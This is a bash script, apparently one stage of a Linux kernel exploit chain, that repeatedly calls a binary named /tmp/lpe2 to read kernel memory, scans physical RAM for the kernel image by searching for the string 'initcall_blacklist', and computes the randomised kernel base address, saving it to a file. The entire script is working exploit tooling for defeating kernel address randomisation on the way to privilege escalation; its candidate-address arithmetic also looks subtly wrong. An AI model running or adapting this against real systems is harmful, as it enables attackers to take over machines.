#!/bin/bash
POB=$((0xffff808000000000)); OUT=/home/user/findbase.log; : > $OUT
echo "== stage A: scan RAM for image (initcall_blacklist @ +0x1000000) ==" | tee -a $OUT
rm -rf /tmp/sc; mkdir -p /tmp/sc; idx=0; chunk=0; r=""; mapfile -t phys
i=0
for ((p=0x8000000;p<0xf0000000;p+=0x200000)); do
  a=$((POB + p + 0x1000000)); r="$r,0x$(printf %x $a):1"; phys[i]=$p; i=$((i+1))
  if [ $((i%250)) -eq 0 ]; then
    ALLUPD=0xffff808000000000 MODE=dump RANGES="${r#,}" OUTDIR=/tmp/sc/c$chunk timeout 90 /tmp/lpe2 >/dev/null 2>&1
    chunk=$((chunk+1)); r=""
  fi
done
[ -n "$r" ] && ALLUPD=0xffff808000000000 MODE=dump RANGES="${r#,}" OUTDIR=/tmp/sc/c$chunk timeout 90 /tmp/lpe2 >/dev/null 2>&1
echo "  chunks=$((chunk+1)) files=$(ls /tmp/sc/*/range*.bin 2>/dev/null|wc -l)" | tee -a $OUT
cands=(); n=0
for f in /tmp/sc/*/range*.bin; do
  [ "$(xxd -p "$f" 2>/dev/null)" = "69" ] || continue
  g=$(basename $(dirname $f)); k=${g#c}; b=${f##*range}; b=${b%.bin}; k=$((10#$b))
  cands[$n]=$((0x8000000 + (k + 250*k) * 0x200000)); n=$((n+1))
done
echo "  byte-'i' candidates: ${#cands[@]}" | tee -a $OUT
find_img=""
for P in "${cands[@]}"; do
  a=$((POB + P + 0x1000000))
  ALLUPD=0xffff808000000000 MODE=dump DUMP_BASE=0x$(printf %x $a) DUMP_LEN=19 OUTFILE=/tmp/chk.bin timeout 20 /tmp/lpe2 >/dev/null 2>&1
  s=$(head -c 18 /tmp/chk.bin 2>/dev/null)
  if [ "$s" = "initcall_blacklist" ]; then find_img=$P; echo "  IMAGE phys=0x$(printf %x $P)" | tee -a $OUT; break; fi
done
[ -z "$find_img" ] && { echo "  image not found" | tee -a $OUT; exit 1; }
echo "== stage B: read relocated pointer at image+0x12342c0 ==" | tee -a $OUT
base_off=$((0x12342c0)); val=0; r=""
for d in 0 1 2 3 4 5 6 7; do r="$r,0x$(printf %x $((POB + find_img + base_off + d))):1"; done
rm -rf /tmp/sb; mkdir -p /tmp/sb
ALLUPD=0xffff808000000000 MODE=dump RANGES="${r#,}" OUTDIR=/tmp/sb timeout 30 /tmp/lpe2 >/dev/null 2>&1
for d in 0 1 2 3 4 5 6 7; do
  b=$(xxd -p /tmp/sb/range0$d.bin 2>/dev/null); b=${b:-00}; val=$((val | (0x$b << (8*d))))
done
echo "  eval ptr = 0x$(printf %x $val)" | tee -a $OUT
KB=$((val - 0xffffffff81aa0bd0 + 0xffffffff81000000))
echo "  KBASE = 0x$(printf %x $KB)" | tee -a $OUT
echo $KB > /home/user/kbase.txt
